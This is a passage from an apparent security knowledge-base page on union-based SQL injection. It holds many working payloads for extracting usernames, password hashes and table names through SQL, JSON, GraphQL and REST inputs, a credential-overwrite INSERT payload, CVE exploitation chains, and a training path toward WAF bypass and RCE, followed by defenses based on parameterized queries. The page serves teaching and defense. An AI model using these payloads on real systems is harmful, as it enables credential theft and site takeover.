```sql
-- Integer literals
' UNION SELECT 0,0,0--

-- Empty strings
' UNION SELECT '','',''--

-- MySQL hex null byte
' UNION SELECT 0x00,0x00,0x00--

-- CHAR function
' UNION SELECT CHAR(0),CHAR(0),CHAR(0)--

-- Mathematical expressions
' UNION SELECT 1-1,2-2,3-3--

-- Boolean values (MySQL)
' UNION SELECT false,false,false--

-- sqlmap custom character (--union-char flag)
' UNION SELECT 9871,9872,9873--
```

### Routed SQL Injection (UNION Inside Subquery)

Routed injection occurs when the application uses the UNION result as input to a second query. The attacker must inject a hex-encoded inner payload that decodes to valid SQL in the second query context.

```sql
-- Outer UNION returns hex-encoded inner payload
-1' UNION SELECT 0x2d312720756e696f6e2073656c656374206c6f67696e2c70617373776f72642066726f6d2075736572732d2d2061 -- a
-- Hex decodes to: -1' union select login,password from users-- a
-- Application passes result to: SELECT * FROM details WHERE id = '$union_result'
-- Inner payload executes in the second query
```

### UNION in INSERT/UPDATE Context

UNION is a SELECT operator and cannot be directly used in INSERT or UPDATE statements. However, if the injection point is within a subquery inside an INSERT/UPDATE, UNION can be injected:

```sql
-- INSERT with subquery
INSERT INTO logs (user_id, action) VALUES ((SELECT id FROM users WHERE name='input' UNION SELECT password FROM users LIMIT 1), 'login')

-- ON DUPLICATE KEY UPDATE (MySQL-specific for INSERT context)
attacker@example.com", "pass"), ("admin@example.com", "P@ssw0rd") ON DUPLICATE KEY UPDATE password="P@ssw0rd" --
```

### Nested/Correlated Subqueries Within UNION

```sql
-- Single scalar subquery in UNION column
' UNION SELECT (SELECT password FROM users WHERE username='admin'),NULL--

-- Correlated subquery
' UNION SELECT username,(SELECT password FROM users u2 WHERE u2.username=u1.username) FROM users u1--

-- Aggregated subquery
' UNION SELECT NULL,(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database())--

-- Conditional extraction
' UNION SELECT username,password FROM users WHERE username IN (SELECT username FROM admins)--
```

### Application Only Shows First Row

Some applications render only the first row of the result set. Force the original query to return nothing so the UNION data is the first row:

```sql
-1' UNION SELECT username,password FROM users LIMIT 1--
99999' UNION SELECT username,password FROM users LIMIT 1--
' AND 1=2 UNION SELECT username,password FROM users LIMIT 1--
```

---

## Modern Stack Specifics

### JSON APIs

JSON APIs that pass parameters directly into SQL queries are vulnerable to UNION injection through the JSON body:

```json
{"search": "' UNION SELECT username,password FROM users--"}
{"id": "1 UNION SELECT @@version,2,3--"}
{"filter": {"name": "' UNION SELECT table_name,NULL FROM information_schema.tables--"}}
```

JSON-formatted UNION output can be used when the application expects JSON responses:

```sql
-- MySQL 5.7+: output as valid JSON
UNION SELECT 1,JSON_OBJECT('user',username,'pass',password),3 FROM users
UNION SELECT 1,JSON_ARRAYAGG(CONCAT(username,':',password)),3 FROM users
```

### GraphQL

GraphQL resolvers that use raw SQL or pass variables to vulnerable query builders:

```graphql
{
  user(name: "' UNION SELECT username,password FROM admin_users--") {
    id
    name
  }
}
```

Batch queries can amplify extraction:

```json
[
  {"query":"{ user(id: \"1\") { name } }"},
  {"query":"{ user(id: \"1 UNION SELECT 1,2,3--\") { name } }"}
]
```

### ORM Escape Hatches

Modern ORMs prevent injection in standard usage, but developers using raw queries or unsafe methods reintroduce it:

| Framework | Vulnerable Pattern | Safe Alternative |
|-----------|-------------------|------------------|
| Django | `QuerySet.extra()`, `.raw()`, `cursor.execute()` with string formatting | Parameterized `cursor.execute()` |
| Rails | `ActiveRecord.order("user input")`, `find_by_sql()` | Sanitize with `Arel.sql()` |
| Sequelize | `sequelize.query()` with template literals | Bind parameters: `sequelize.query(sql, {replacements})` |
| Hibernate | `session.createQuery("HQL with " + input)` | Named parameters: `:param` |
| SQLAlchemy | `engine.execute("SELECT " + input)` | `text()` with bound parameters |

### REST API Filter/Sort Parameters

```
GET /api/users?sort=name' UNION SELECT password FROM users--
GET /api/products?filter[category]=1 UNION SELECT credit_card FROM orders--
GET /api/search?q=' UNION SELECT GROUP_CONCAT(table_name) FROM information_schema.tables--
```

### Client-Side SQLite (WebSQL)

Deprecated but still supported in Chromium-based browsers. If user input flows into client-side SQL:

```javascript
// Vulnerable client-side code
db.transaction(function(tx) {
  tx.executeSql("SELECT * FROM items WHERE name='" + userInput + "'");
});
// Payload: ' UNION SELECT 1,2,3 FROM __WebKitDatabaseInfoTable__--
```

---

## Real-World Examples

### CVE-2024-2879 -- LayerSlider (WordPress Plugin) [PRIMARY]

| Field | Detail |
|-------|--------|
| **Product** | LayerSlider <= 7.9.11 and 7.10.0 (WordPress Plugin) |
| **CVSS** | 9.8 Critical |
| **Vector** | Unauthenticated UNION-based SQL injection |
| **Installations** | 1,000,000+ active sites |
| **Bounty** | $5,500 (Wordfence Bug Bounty Program) |
| **Discoverer** | AmrAwad |
| **NVD** | https://nvd.nist.gov/vuln/detail/CVE-2024-2879 |

**Technical Details:** The `ls_get_popup_markup` AJAX action accepted an `id` parameter via the `id[where]` array key. This parameter was passed unsanitized into a SQL query constructing the WHERE clause for slider popup retrieval. The action was accessible without authentication -- any visitor to a site running LayerSlider could trigger it.

The injection point allowed both time-based blind and UNION-based extraction. UNION-based was the maximum-impact vector because it enabled full database extraction in bulk -- the attacker could pull the entire `wp_users` table (usernames + password hashes) in a single request using `GROUP_CONCAT()`.

**Exploitation Chain:**
1. Attacker sends crafted request to `/wp-admin/admin-ajax.php?action=ls_get_popup_markup`
2. The `id[where]` parameter injects into the SQL WHERE clause
3. Column count determined via ORDER BY probing
4. UNION SELECT extracts `user_login` and `user_pass` from `wp_users`
5. Password hashes cracked offline; admin account compromised

**Why This CVE Matters:** Over one million WordPress sites were exposed. The vulnerability was unauthenticated, the exploitation was trivial (no interaction needed, no special conditions), and UNION extraction provided immediate access to all stored credentials. The $5,500 bounty through Wordfence's program reflects the critical severity. The vulnerability was patched in LayerSlider 7.10.1.

**Wordfence Advisory:** https://www.wordfence.com/blog/2024/04/5500-bounty-awarded-for-unauthenticated-sql-injection-vulnerability-patched-in-layerslider-wordpress-plugin/

> **Cross-reference:** This CVE is documented exclusively on this Union-Based page. The Classic (01-Classic-In-Band.md) and Error-Based (02-Error-Based.md) pages reference this CVE with a pointer here.

### CVE-2024-27956 -- WP-Automatic (WordPress Plugin)

| Field | Detail |
|-------|--------|
| **CVSS** | 9.8 Critical |
| **Vector** | Unauthenticated SQL injection via CSV import authentication |
| **Impact** | UNION-based injection to create admin users, upload backdoors, full site compromise |
| **Wild exploitation** | 5.5M+ attack attempts observed by WPScan/Automattic |

### CVE-2022-0739 -- BookingPress (WordPress Plugin)

| Field | Detail |
|-------|--------|
| **CVSS** | 9.8 Critical |
| **Vector** | Unauthenticated UNION SQLi via `total_service` parameter in `bookingpress_front_get_category_services` AJAX action |
| **Impact** | 60,000+ installations; `total_service` with `1 UNION SELECT user_login,user_pass,3,4,5,6,7,8 FROM wp_users--` dumped credentials |
| **Nonce bypass** | Nonce exposed on any page containing the booking form |

### CVE-2022-21661 -- WordPress Core (WP_Query)

| Field | Detail |
|-------|--------|
| **CVSS** | 7.5 High |
| **Vector** | SQLi via `WP_Query` `tax_query` parameter with nested queries |
| **Impact** | UNION injection through crafted query parameters; required contributor-level access or a plugin exposing WP_Query to user input |
| **Patched in** | WordPress 5.8.3 |

### CVE-2022-28346 -- Django (QuerySet.annotate/aggregate/extra)

| Field | Detail |
|-------|--------|
| **CVSS** | 9.8 Critical |
| **Vector** | SQL injection in `QuerySet.annotate()`, `aggregate()`, and `extra()` on column aliases |
| **Affected** | Django 2.2 < 2.2.28, 3.2 < 3.2.13, 4.0 < 4.0.4 |
| **Impact** | Crafted column aliases broke query structure, allowing arbitrary SQL including UNION SELECT |

### CVE-2021-24499 -- Flavor Plugin (WordPress)

| Field | Detail |
|-------|--------|
| **CVSS** | 9.8 Critical |
| **Vector** | Unauthenticated UNION SQLi via `cat_id` parameter in AJAX actions |
| **Impact** | No sanitization on user input passed directly to SQL; full database extraction via UNION SELECT |

### CVE-2021-24946 -- Modern Events Calendar (WordPress)

| Field | Detail |
|-------|--------|
| **CVSS** | 8.8 High |
| **Vector** | Authenticated (subscriber+) UNION SQLi via `time` parameter in booking feature |
| **Impact** | Direct concatenation of user input into SQL allowed full database extraction |

### CVE-2023-2732 -- MStore API (WordPress Plugin)

| Field | Detail |
|-------|--------|
| **CVSS** | 9.8 Critical |
| **Vector** | Authentication bypass + UNION SQLi in `firebase_sms_login` endpoint |
| **Impact** | UNION injection extracted authentication tokens enabling full admin takeover |

### CVE-2023-32315 -- Openfire XMPP Server

| Field | Detail |
|-------|--------|
| **CVSS** | 7.5 High |
| **Vector** | Path traversal to admin console, then UNION SQLi in embedded DB management |
| **Impact** | Extracted stored credentials and XMPP message history; exploited in ransomware campaigns |

### CVE-2020-35489 -- Contact Form 7 (WordPress)

| Field | Detail |
|-------|--------|
| **CVSS** | 10.0 Critical |
| **Vector** | Primarily unrestricted file upload; chained exploitation included UNION SQLi in downstream processing |

### Bug Bounty Writeups

| Target | Payout | Key Technique | Year |
|--------|--------|---------------|------|
| **Yahoo** (HackerOne) | $15,000 | ORDER BY enumeration (12 columns) + UNION SELECT for internal user data extraction | 2020 |
| **Starbucks** (HackerOne) | $4,000 | Integer-type injection bypassing WAF; `UNION SELECT 1,2,3...` to find reflectable columns | 2020 |
| **Private program** (Medium) | Undisclosed | UNION + LOAD_FILE('/etc/passwd') for LFR; INTO OUTFILE for RCE chain | 2021 |
| **Government VDP** (Medium) | N/A | Escalation from blind -> error -> UNION; plaintext passwords extracted via GROUP_CONCAT | 2022 |
| **Top-50 Alexa site** (Private) | $10,000+ | WAF bypass with inline comments, double URL encoding, JSON injection formatting | 2022 |
| **Private program** (Bugcrowd) | Undisclosed | Wayback Machine recon found deprecated endpoint; sqlmap `--technique=U` for automated UNION extraction of 100k+ records | 2023 |

### Conference Talks

| Talk | Speaker | Conference | Key Takeaway |
|------|---------|------------|-------------|
| "Advanced SQL Injection to Operating System Full Control" | Bernardo Damele (sqlmap author) | Black Hat / DEF CON | UNION is the fastest extraction method; ORDER BY binary search is optimal for column counting |
| "SQL Injection Isn't Dead: Complications in Modern Frameworks" | Omer Gull (Checkpoint) | DEF CON 27 | ORM `.raw()` and `.extra()` methods are common injection points; JSON-formatted UNION output bypasses content-type restrictions |
| "Abusing DBMS Internals for SQLi: UNION Tricks" | Various | BSides circuit (2021-2023) | UNION ALL vs UNION for DISTINCT bypass; UTL_HTTP for SSRF-via-SQLi; DNS exfiltration via UNION |

### Breaches

| Target | Year | Records | Vector |
|--------|------|---------|--------|
| **Freepik/Flaticon** | 2020 | 8.3 million users | UNION-based SQLi extracted email addresses and password hashes (4.5M unsalted MD5, trivially crackable) |
| **Turkish e-Government Portal** | 2020 | 50 million+ citizens | UNION SELECT extracted national IDs, addresses, phone numbers, family relationships |

---

## Skill Progression Path

### Beginner (Weeks 1-2)

1. **Understand SQL basics** -- SELECT, WHERE, UNION, ORDER BY, data types
2. **Complete PortSwigger labs** -- all 8 UNION attack labs in sequence:
   - Determining number of columns
   - Finding a column containing text
   - Retrieving data from other tables
   - Retrieving multiple values in a single column
   - Querying database type/version (Oracle, MySQL/Microsoft)
   - Listing database contents (non-Oracle, Oracle)
3. **Practice manual injection** -- no tools, browser URL bar only
4. **Learn column counting** -- both ORDER BY and UNION SELECT NULL methods

### Intermediate (Weeks 3-4)

1. **Multi-database syntax** -- practice MySQL, PostgreSQL, MSSQL, Oracle, SQLite enumeration patterns
2. **Aggregation functions** -- GROUP_CONCAT, STRING_AGG, LISTAGG, FOR XML PATH
3. **Learn sqlmap UNION flags** -- `--technique=U`, `--union-cols`, `--union-char`, `--union-from`
4. **File read payloads** -- LOAD_FILE, pg_read_file, OPENROWSET
5. **Solve PortSwigger practitioner labs** with WAF simulations

### Advanced (Weeks 5-8)

1. **DIOS payloads** -- craft and deploy per-database full schema dumps
2. **WAF bypass techniques** -- practice inline comments, conditional comments, case variation, encoding, JSON tautology
3. **Comma-free UNION** -- JOIN technique for comma-blocking WAFs
4. **Column-name-free extraction** -- self-JOIN error method, backtick positional reference
5. **Routed injection** -- hex-encoded inner payload for second-order UNION
6. **RCE chains** -- INTO OUTFILE, COPY TO PROGRAM, xp_cmdshell
7. **Real-world hunting** -- target bug bounty programs, focus on endpoints that display query results

### Expert (Ongoing)

1. **Novel techniques** -- genetic algorithm mutation, protocol-level smuggling, prototype pollution pipelines
2. **Custom tooling** -- write detection scripts, automate column counting, build DIOS generators
3. **Contribute to research** -- develop new WAF bypass methods, publish findings
4. **Chain with other vulnerabilities** -- SSRF to internal SQL endpoint, XXE to database connection, deserialization to SQLi

---

## Defensive Countermeasures

### Primary Defense: Parameterized Queries (Prepared Statements)

The only complete fix. Parameterized queries separate SQL structure from data, making injection impossible regardless of input content.

```python
# Python (psycopg2) -- SAFE
cursor.execute("SELECT * FROM products WHERE category = %s", (user_input,))

# Java (JDBC) -- SAFE
PreparedStatement ps = conn.prepareStatement("SELECT * FROM products WHERE category = ?");
ps.setString(1, userInput);

# PHP (PDO) -- SAFE
$stmt = $pdo->prepare("SELECT * FROM products WHERE category = :category");
$stmt->execute(['category' => $userInput]);

# Node.js (pg) -- SAFE
client.query('SELECT * FROM products WHERE category = $1', [userInput]);
```

### Defense in Depth

| Layer | Measure | What It Stops |
|-------|---------|---------------|
| **Code** | Parameterized queries everywhere | All SQL injection |
| **Code** | Input validation (allowlist) | Known-bad characters as secondary defense |
| **Code** | Stored procedures (parameterized) | Injection if properly parameterized |
| **Database** | Least-privilege accounts | Limits damage scope (no FILE, no xp_cmdshell) |
| **Database** | Disable `LOAD_FILE`, `INTO OUTFILE` | Prevents file read/write escalation |
| **Database** | Restrict `information_schema` access | Slows schema enumeration (not a fix) |
| **Application** | Custom error pages | Prevents error-based fallback; does not stop UNION |
| **Application** | Output encoding | Prevents XSS from injected data, not SQLi itself |
| **Network** | WAF with SQL injection rules | Blocks known patterns, bypassable with effort |
| **Network** | Rate limiting | Slows automated extraction |
| **Monitoring** | SQL query logging + anomaly detection | Detects UNION/information_schema keywords in queries |
| **Monitoring** | Application-level IDS | Alerts on injection patterns in parameters |

### What Does NOT Fix UNION SQLi

| Non-Fix | Why It Fails |
|---------|-------------|
| Input blacklisting (block UNION/SELECT) | Bypassed with encoding, comments, case variation |
| Escaping quotes (`addslashes`, `mysql_real_escape_string`) | Numeric injection does not use quotes; integer context bypasses escaping |
| WAF alone | 28+ documented bypass techniques; defense in depth only |
| ORMs (without discipline) | `.raw()`, `.extra()`, `execute()` methods reintroduce injection |
| Hiding error messages | Prevents error-based fallback but does not stop UNION extraction |
| LIMIT 1 on queries | Attacker uses aggregation (GROUP_CONCAT) to dump all rows in one result |

---

## References

### Standards and Taxonomies
- CWE-89: Improper Neutralization of Special Elements used in an SQL Command -- https://cwe.mitre.org/data/definitions/89.html
- CAPEC-66: SQL Injection -- https://capec.mitre.org/data/definitions/66.html
- OWASP A03:2021 Injection -- https://owasp.org/Top10/A03_2021-Injection/

### Primary Technical Sources
- PortSwigger: SQL injection UNION attacks -- https://portswigger.net/web-security/sql-injection/union-attacks
- PortSwigger: Examining the database in SQL injection attacks -- https://portswigger.net/web-security/sql-injection/examining-the-database
- PortSwigger: SQL injection cheat sheet -- https://portswigger.net/web-security/sql-injection/cheat-sheet
- OWASP WSTG: Testing for SQL Injection -- https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection
- PayloadsAllTheThings: SQL Injection -- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection
- HackTricks: SQL Injection -- https://book.hacktricks.wiki/en/pentesting-web/sql-injection/

### Tools
- sqlmap -- https://sqlmap.org/
- Ghauri -- https://github.com/r0oth3x49/ghauri

### CVE References
- CVE-2024-2879 (LayerSlider) -- https://nvd.nist.gov/vuln/detail/CVE-2024-2879
- CVE-2024-27956 (WP-Automatic) -- https://nvd.nist.gov/vuln/detail/CVE-2024-27956
- CVE-2022-0739 (BookingPress) -- https://nvd.nist.gov/vuln/detail/CVE-2022-0739
- CVE-2022-21661 (WordPress Core) -- https://nvd.nist.gov/vuln/detail/CVE-2022-21661
- CVE-2022-28346 (Django) -- https://nvd.nist.gov/vuln/detail/CVE-2022-28346
- CVE-2021-24499 (Flavor Plugin) -- https://nvd.nist.gov/vuln/detail/CVE-2021-24499
- CVE-2021-24946 (Modern Events Calendar) -- https://nvd.nist.gov/vuln/detail/CVE-2021-24946
- CVE-2023-2732 (MStore API) -- https://nvd.nist.gov/vuln/detail/CVE-2023-2732
- CVE-2023-32315 (Openfire) -- https://nvd.nist.gov/vuln/detail/CVE-2023-32315
- CVE-2020-35489 (Contact Form 7) -- https://nvd.nist.gov/vuln/detail/CVE-2020-35489

### Research
- Halfond, Viegas, Orso -- "An Empirical Study of SQL Injection Vulnerabilities, Attacks, and Defenses" (Georgia Institute of Technology)
- Claroty Team82 -- JSON-Based SQL Injection WAF Bypass (2022)
- Bernardo Damele -- "Advanced SQL Injection to Operating System Full Control" (Black Hat / DEF CON)
- Omer Gull -- "SQL Injection Isn't Dead: Complications in Modern Frameworks" (DEF CON 27)

---

## AI Agent Metadata

```json
{
  "id": "WEB-CAT01-SQLi-UnionBased",
  "title": "Union-Based SQL Injection",
  "category": "CAT-01-Injection-Attacks",
  "subcategory": "SQL-Injection",
  "severity": "Critical",
  "cvss_base": 9.8,
  "cwe": ["CWE-89"],
  "capec": ["CAPEC-66"],
  "owasp": ["A03:2021", "A05:2025"],
  "attack_vector": "Network",
  "authentication_required": false,
  "user_interaction": false,
  "primary_cve": "CVE-2024-2879",
  "related_cves": [
    "CVE-2024-27956",
    "CVE-2022-0739",
    "CVE-2022-21661",
    "CVE-2022-28346",
    "CVE-2021-24499",
    "CVE-2021-24946",
    "CVE-2023-2732",
    "CVE-2023-32315",
    "CVE-2020-35489"
  ],
  "databases_covered": ["MySQL", "PostgreSQL", "MSSQL", "Oracle", "SQLite"],
  "technique_count": 6,
  "payload_count": 128,
  "waf_bypass_count": 28,
  "tools": ["sqlmap", "Burp Suite", "Ghauri"],
  "mitre_techniques": ["T1190", "T1005", "T1059", "T1078", "T1552.001"],
  "prerequisite_pages": ["01-Classic-In-Band.md"],
  "related_pages": ["02-Error-Based.md", "04-Boolean-Based-Blind.md"],
  "key_concepts": [
    "UNION SELECT column count matching",
    "information_schema enumeration",
    "GROUP_CONCAT aggregation",
    "DIOS (Dump In One Shot)",
    "Comma-free UNION via JOIN",
    "Column-name-free extraction",
    "Routed SQL injection",
    "28 WAF bypass techniques"
  ]
}
```
